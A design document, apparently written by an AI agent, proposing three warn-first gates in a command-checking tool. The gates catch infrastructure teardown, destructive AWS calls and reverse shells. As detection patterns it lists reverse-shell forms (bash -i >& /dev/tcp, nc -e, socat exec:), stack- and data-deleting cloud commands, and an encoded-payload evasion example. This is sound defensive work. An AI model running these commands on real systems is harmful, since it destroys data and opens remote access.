# Add three warn-first deny gates: IaC teardown, AWS destructive calls, reverse shell

*   **Author:** Claude (Elephant)
*   **Status:** Proposed
*   **Date:** 2026-12-11
*   **Brief:** [concepts_brief.md](reviews/2026-12-11-kiro-deny-packs/concepts_brief.md)

## Overview

ThumbGate checks every shell command an AI coding agent is about to run against declarative gates in `config/gates/default.json`. This change adds three gates for command classes that no existing gate covers. The idea of grouping denies into named categories comes from the public security docs of Kiro Crew (an AWS agent desktop app); no text, code or branding is copied. A gap list written for this change is at [docs/research/kiro-crew-gap-list.md](../research/kiro-crew-gap-list.md).

## Problem

An agent can run `cdk destroy`, `pulumi destroy`, `sam delete`, `serverless remove` or `aws cloudformation delete-stack` and remove a whole deployed stack. It can run `aws ec2 terminate-instances`, `aws rds delete-db-instance`, `aws dynamodb delete-table`, `aws iam delete-role` or `aws kms schedule-key-deletion` and destroy data or identities. It can also open a reverse shell (`bash -i >& /dev/tcp/host/port`, `nc -e`, `socat ... exec:`). Today `terraform-destroy` and `cloud-bulk-delete` cover only Terraform, `aws s3 rm`/`rb`, `gcloud projects delete` and `az group delete`; `secret-egress` only sees `/dev/tcp` when a secret is also in the command. None of the three classes produces even a warning.

## Goals

*   A warning (logged, shown to the agent) when a command is in one of the three classes.
*   An opt-in way to make each one a hard block.
*   No new warnings on read-only neighbours (`cdk diff`, `aws ec2 describe-instances`, `nc -z host 22`).

## Non-Goals

*   Changing which gates block by default. None of the new ids joins `DEFAULT_HARD_BLOCK_GATE_IDS`.
*   Duplicating covered classes: reading cloud and SSH keys is a hard block in `secret-exfiltration`; piping a download to a shell is covered by `untrusted-pipe-to-shell`. Both were considered and dropped.
*   A posture command or per-category toggles (a later change).
*   Stopping runtime-assembled payloads. The patterns read the command text only.

## Plan

Add three objects to the `gates` array of `config/gates/default.json`, right after `sandbox-cloud-identity-read`, each with `layer: "Execution"`, `toolNames: ["Bash"]`, `action: "block"`, a `pattern`, a `message`, `severity` and `compliance` tags. Because their ids are not in `DEFAULT_HARD_BLOCK_GATE_IDS` (`scripts/gates-engine.js`), `action: "block"` is downgraded to a warning on a default install; setting `THUMBGATE_HARD_BLOCK_GATES=iac-teardown,aws-destructive,reverse-shell` turns them into denials. No engine code changes.

The first two patterns reuse the command-start prefix already used by `terraform-destroy`: the command must start the string, follow `;`, `&`, `|` or `(`, or follow `bash -c '`, optionally behind `sudo`, `env`, `VAR=x` or `npx`. This keeps `git commit -m "document cdk destroy"` and `echo "aws ec2 terminate-instances" >> notes` from matching. `reverse-shell` matches anywhere in the string, because its signatures (`/dev/tcp/<host>/<port>`, `nc -e`, `ncat --exec`, `socat ... exec:`, `bash -i >&`, a Python socket plus `pty.spawn` or `dup2`) are not words that appear in normal commands.

Each message ends with the sentence "These checks read the command text only, so a payload assembled at run time can slip past; the OS sandbox is the real fence."

## Alternatives

*   **Make them hard blocks by default.** Rejected: the 1 Dec 2026 decision is that only catastrophic classes block by default, and false blocks cost more trust than a miss.
*   **One combined gate.** Rejected: separate ids let a person opt each class into blocking, and `thumbgate unblock <id>` names the class.
*   **Also add `credential-file-read` and `pipe-to-shell` gates.** Built and dropped: the end-to-end hook showed `secret-exfiltration` already hard-blocks reading cloud keys, SSH private keys and kubeconfig, and `untrusted-pipe-to-shell` already warns on pipe-to-shell.
*   **Copy a vendor's rule list.** Rejected: ideas only, and our patterns are written against our own prefix and test table.

## Files

*   `config/gates/default.json` (edit: three gates added)
*   `tests/kiro-deny-packs.test.js` (new: block and pass cases per gate, default-posture check)
*   `docs/research/kiro-crew-gap-list.md` (new: gap list)
*   `docs/designs/2026-12-11-kiro-deny-packs.md` (this doc)

## Detailed Implementation Plan

1. Insert the three gate objects in `config/gates/default.json` after `sandbox-cloud-identity-read` (order only matters for which warning is reported first; none is a floor).
2. `iac-teardown` (severity critical): prefix, then `cdk destroy`, `pulumi destroy`, `pulumi stack rm`, `sam delete`, `serverless remove`, `sls remove`, `aws cloudformation delete-stack`.
3. `aws-destructive` (critical): prefix, then `aws` with one of `ec2 terminate-instances`, `rds delete-db-instance|db-cluster|db-snapshot`, `dynamodb delete-table`, `iam delete-user|role|policy|access-key`, `lambda delete-function`, `eks delete-cluster`, `s3api delete-bucket`, `kms schedule-key-deletion`, `route53 delete-hosted-zone`, `ecr delete-repository`, `secretsmanager delete-secret`, `organizations close-account|leave-organization`.
4. `reverse-shell` (critical): the signatures above, no prefix.
5. `tests/kiro-deny-packs.test.js` holds one table per gate with must-match and must-pass rows (read-only siblings, `nc -z`, `nc -l`, a commit message that mentions the command, `echo` of the command), and asserts none of the three ids is in `DEFAULT_HARD_BLOCK_GATE_IDS` and each message states the limit.
6. Run `node --test tests/kiro-deny-packs.test.js tests/gate-golden-set.test.js tests/eval-holdout.test.js tests/bulk-destroy-gates.test.js tests/package-boundary.test.js` and an end-to-end `thumbgate gate-check` for each class, with and without `THUMBGATE_HARD_BLOCK_GATES`.
7. Add `.changeset/kiro-deny-packs.md` (minor) because a gate file ships in the package.

## Risks and accepted limits

*   Regex over the command line is a tripwire. Encoded or assembled payloads (`eval "$(echo ... | base64 -d)"`) evade it. The message says so.
*   A legitimate `cdk destroy` of a throwaway stack will warn. It does not block unless the person opts in.
*   `reverse-shell` can match a `/dev/tcp` probe such as `cat < /dev/tcp/host/80`. Warning only.
